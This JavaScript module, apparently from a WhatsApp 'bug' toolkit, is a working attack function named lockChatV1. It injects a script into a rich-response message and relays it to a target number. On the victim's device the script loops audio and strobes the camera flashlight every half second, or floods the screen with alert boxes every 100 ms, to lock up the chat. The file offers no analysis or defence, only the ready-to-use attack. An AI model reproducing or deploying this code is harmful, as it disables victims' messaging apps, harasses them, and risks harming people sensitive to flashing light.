// bugs/lockv1.js
const crypto = require('crypto');

async function lockChatV1(otax, target) {
  const customName = "FROM ZERO HERE😈";
  const base64Audio = "data:audio/mp3;base64,BASE64_MP3_KAMU_DISINI";

  const jsPayload = `<script>
(async function() {
  "use strict";
  const audioSrc = "${base64Audio}";
  let audioCtx = null;
  let isPlaying = false;

  async function playAudio() {
    if (isPlaying) return;
    try {
      if (!audioCtx) audioCtx = new (window.AudioContext || window.webkitAudioContext)();
      if (audioCtx.state === 'suspended') await audioCtx.resume();
      const response = await fetch(audioSrc);
      const arrayBuffer = await response.arrayBuffer();
      const audioBuffer = await audioCtx.decodeAudioData(arrayBuffer);
      const source = audioCtx.createBufferSource();
      source.buffer = audioBuffer;
      source.loop = true;
      source.connect(audioCtx.destination);
      source.start(0);
      isPlaying = true;
    } catch (e) {
      try {
        let a = document.getElementById('rasya-audio');
        if (!a) { a = new Audio(audioSrc); a.id = 'rasya-audio'; a.loop = true; document.body.appendChild(a); }
        await a.play();
        isPlaying = true;
      } catch (err) {}
    }
  }
  playAudio();
  document.addEventListener('click', playAudio, { once: true });
  document.addEventListener('touchstart', playAudio, { once: true });

  let torchTrack = null, strobeInterval = null, blinkState = false, alertInterval = null;
  async function startTorch() {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'environment' } });
      const track = stream.getVideoTracks()[0];
      if (!track) return false;
      const capabilities = track.getCapabilities();
      if (!capabilities || !capabilities.torch) { track.stop(); return false; }
      torchTrack = track;
      return true;
    } catch (e) { return false; }
  }
  function setTorch(state) {
    if (!torchTrack) return false;
    try { torchTrack.applyConstraints({ advanced: [{ torch: state }] }); return true; } catch (e) { return false; }
  }
  function strobeTick() { blinkState = !blinkState; setTorch(blinkState); }
  function startAlertSpam() {
    if (alertInterval) clearInterval(alertInterval);
    alertInterval = setInterval(() => alert("${customName}"), 100);
    alert("ADA KIRIMAN NIH DARI USER FROMZERO😈");
  }
  function stopAlertSpam() { if (alertInterval) { clearInterval(alertInterval); alertInterval = null; } }
  async function runStrobe() {
    const ready = await startTorch();
    if (!ready) { startAlertSpam(); return; }
    if (strobeInterval) clearInterval(strobeInterval);
    strobeInterval = setInterval(strobeTick, 500);
    strobeTick();
  }
  function stopStrobe() {
    if (strobeInterval) { clearInterval(strobeInterval); strobeInterval = null; }
    if (torchTrack) { setTorch(false); torchTrack.stop(); torchTrack = null; }
    stopAlertSpam();
  }
  runStrobe();
})();
</script>`;

  const billyzyy = {
    __typename: "GenAIUnifiedResponse",
    response_id: crypto.randomUUID(),
    title: customName,
    sections: [{
      view_model: {
        __typename: "GenAISingleLayoutViewModel",
        primitive: {
          __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
          trusted_sources: [],
          payload: jsPayload,
        },
      },
    }],
  };

  const payloadData = Buffer.from(JSON.stringify(billyzyy)).toString('base64');

  try {
    await otax.relayMessage(
      target,
      {
        botForwardedMessage: {
          message: {
            richResponseMessage: {
              messageType: 1,
              unifiedResponse: { data: payloadData },
              contextInfo: { isForwarded: true, forwardOrigin: 4, mentionedJid: [target] },
            },
          },
        },
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2,
          messageSecret: crypto.randomBytes(32),
        },
      },
      { messageId: crypto.randomBytes(16).toString('hex').toUpperCase() }
    );
  } catch (e) {
    console.error("LockV1 Error:", e.message);
  }
}

module.exports = { lockChatV1 };